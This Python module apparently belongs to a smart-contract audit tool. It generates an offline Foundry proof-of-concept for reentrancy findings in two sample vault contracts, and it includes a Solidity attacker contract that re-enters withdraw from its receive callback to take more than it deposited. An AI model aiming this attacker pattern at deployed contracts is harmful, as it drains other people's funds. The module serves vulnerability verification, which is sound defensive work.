from __future__ import annotations

import re
from pathlib import Path
from typing import Any, Optional

from analysis.sandbox import HARDENED_FOUNDRY_TOML, validate_solidity_input

FOUNDRY_CONFIG = HARDENED_FOUNDRY_TOML

_SUPPORTED_REENTRANCY_CONTRACTS = ("SimpleReentrancy", "TreasuryVault")


def _build_reentrancy_test(contract_name: str) -> str:
    """Render a deterministic Foundry reentrancy + fuzz PoC against a deposit/withdraw vault."""
    return f"""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/{contract_name}.sol";

interface Vm {{
    function deal(address account, uint256 newBalance) external;
}}

contract ReentrantAttacker {{
    {contract_name} public immutable target;
    uint256 private reentryCount;

    constructor({contract_name} target_) {{
        target = target_;
    }}

    function depositToTarget() external payable {{
        target.deposit{{value: msg.value}}();
    }}

    function attack() external {{
        target.withdraw();
    }}

    receive() external payable {{
        if (reentryCount == 0) {{
            reentryCount = 1;
            target.withdraw();
        }}
    }}
}}

contract PoCReentrancyTest {{
    Vm private constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function test_ReentrancyDrainsMoreThanDeposited() public {{
        uint256 attackerBalance = _runExploit(10 ether);

        require(
            attackerBalance == 2 ether,
            "Expected attacker to withdraw twice"
        );
    }}

    function testFuzz_ReentrancyDrainsMoreThanDeposited(
        uint96 victimSeed
    ) public {{
        uint256 victimDeposit =
            2 ether + (uint256(victimSeed) % 8 ether);

        uint256 attackerBalance = _runExploit(victimDeposit);

        require(
            attackerBalance == 2 ether,
            "Reentrancy exploit did not extract twice"
        );
    }}

    function _runExploit(
        uint256 victimDeposit
    ) private returns (uint256) {{
        {contract_name} target = new {contract_name}();
        ReentrantAttacker attacker = new ReentrantAttacker(target);

        // Seed the vulnerable contract with a victim's funds.
        vm.deal(address(this), victimDeposit);
        target.deposit{{value: victimDeposit}}();

        // The attacker deposits 1 ETH.
        // The test contract pays the attacker's initial deposit.
        vm.deal(address(this), 1 ether);
        attacker.depositToTarget{{value: 1 ether}}();

        // One withdrawal recursively triggers a second withdrawal.
        attacker.attack();

        require(
            address(target).balance == victimDeposit - 1 ether,
            "Unexpected remaining vault balance"
        );

        return address(attacker).balance;
    }}
}}
"""


def _detect_supported_vault(source_code: str) -> Optional[str]:
    """Return matching supported vulnerable vault contract name if CEI violation pattern holds."""
    matched_name: Optional[str] = None
    for name in _SUPPORTED_REENTRANCY_CONTRACTS:
        if re.search(rf"\bcontract\s+{name}\b", source_code):
            matched_name = name
            break
    if not matched_name:
        return None

    has_deposit = re.search(r"\bfunction\s+deposit\s*\(", source_code)
    has_withdraw = re.search(r"\bfunction\s+withdraw\s*\(", source_code)
    call_match = re.search(r"\.call\s*\{\s*value\s*:\s*[A-Za-z_][A-Za-z0-9_]*\s*\}", source_code)
    zero_match = re.search(r"balances\s*\[\s*msg\.sender\s*\]\s*=\s*0", source_code)

    if not (has_deposit and has_withdraw and call_match and zero_match):
        return None

    # Require external ETH call before clearing balances[msg.sender] (CEI violation)
    if call_match.start() >= zero_match.start():
        return None

    return matched_name


def synthesize_poc(
    source_code: str,
    finding: dict[str, Any],
    output_dir: str | Path,
) -> dict[str, Any]:
    """Generate an offline Foundry PoC for supported sample reentrancy vaults.

    Supports SimpleReentrancy and TreasuryVault (deposit/withdraw with external
    msg.sender.call before balance zeroing). Deterministic template, not live LLM.
    Unsupported or CEI-safe contracts are rejected instead of fabricated.
    """
    if not isinstance(finding, dict):
        raise TypeError("finding must be a dictionary")

    validate_solidity_input(source_code)

    severity = str(finding.get("severity", "")).strip()
    if severity not in {"Critical", "High"}:
        return {
            "generated": False,
            "reason": "PoC generation is restricted to Critical or High findings.",
        }

    identity = f"{finding.get('id', '')} {finding.get('title', '')}".lower()
    if "reentrancy" not in identity and "swc-107" not in identity:
        return {
            "generated": False,
            "reason": "No supported reentrancy finding was identified.",
        }

    contract_name = _detect_supported_vault(source_code)
    if not contract_name:
        return {
            "generated": False,
            "reason": (
                "The source does not match a supported vulnerable vault template "
                "(SimpleReentrancy or TreasuryVault). No generic exploit was fabricated."
            ),
        }

    project_dir = Path(output_dir)
    source_dir = project_dir / "src"
    test_dir = project_dir / "test"
    source_dir.mkdir(parents=True, exist_ok=True)
    test_dir.mkdir(parents=True, exist_ok=True)

    source_rel = f"src/{contract_name}.sol"
    test_rel = "test/PoCReentrancy.t.sol"

    (project_dir / source_rel).write_text(source_code, encoding="utf-8")
    (project_dir / test_rel).write_text(
        _build_reentrancy_test(contract_name), encoding="utf-8"
    )
    (project_dir / "foundry.toml").write_text(FOUNDRY_CONFIG, encoding="utf-8")

    return {
        "generated": True,
        "generator": "offline-deterministic-template",
        "live_llm_used": False,
        "contract_name": contract_name,
        "project_dir": str(project_dir),
        "test_path": test_rel,
        "source_path": source_rel,
        "finding_id": finding.get("id"),
        "description": (
            f"The attacker deposits 1 ETH into {contract_name} and recursively calls "
            "withdraw during its receive callback before balances[msg.sender] is cleared."
        ),
    }
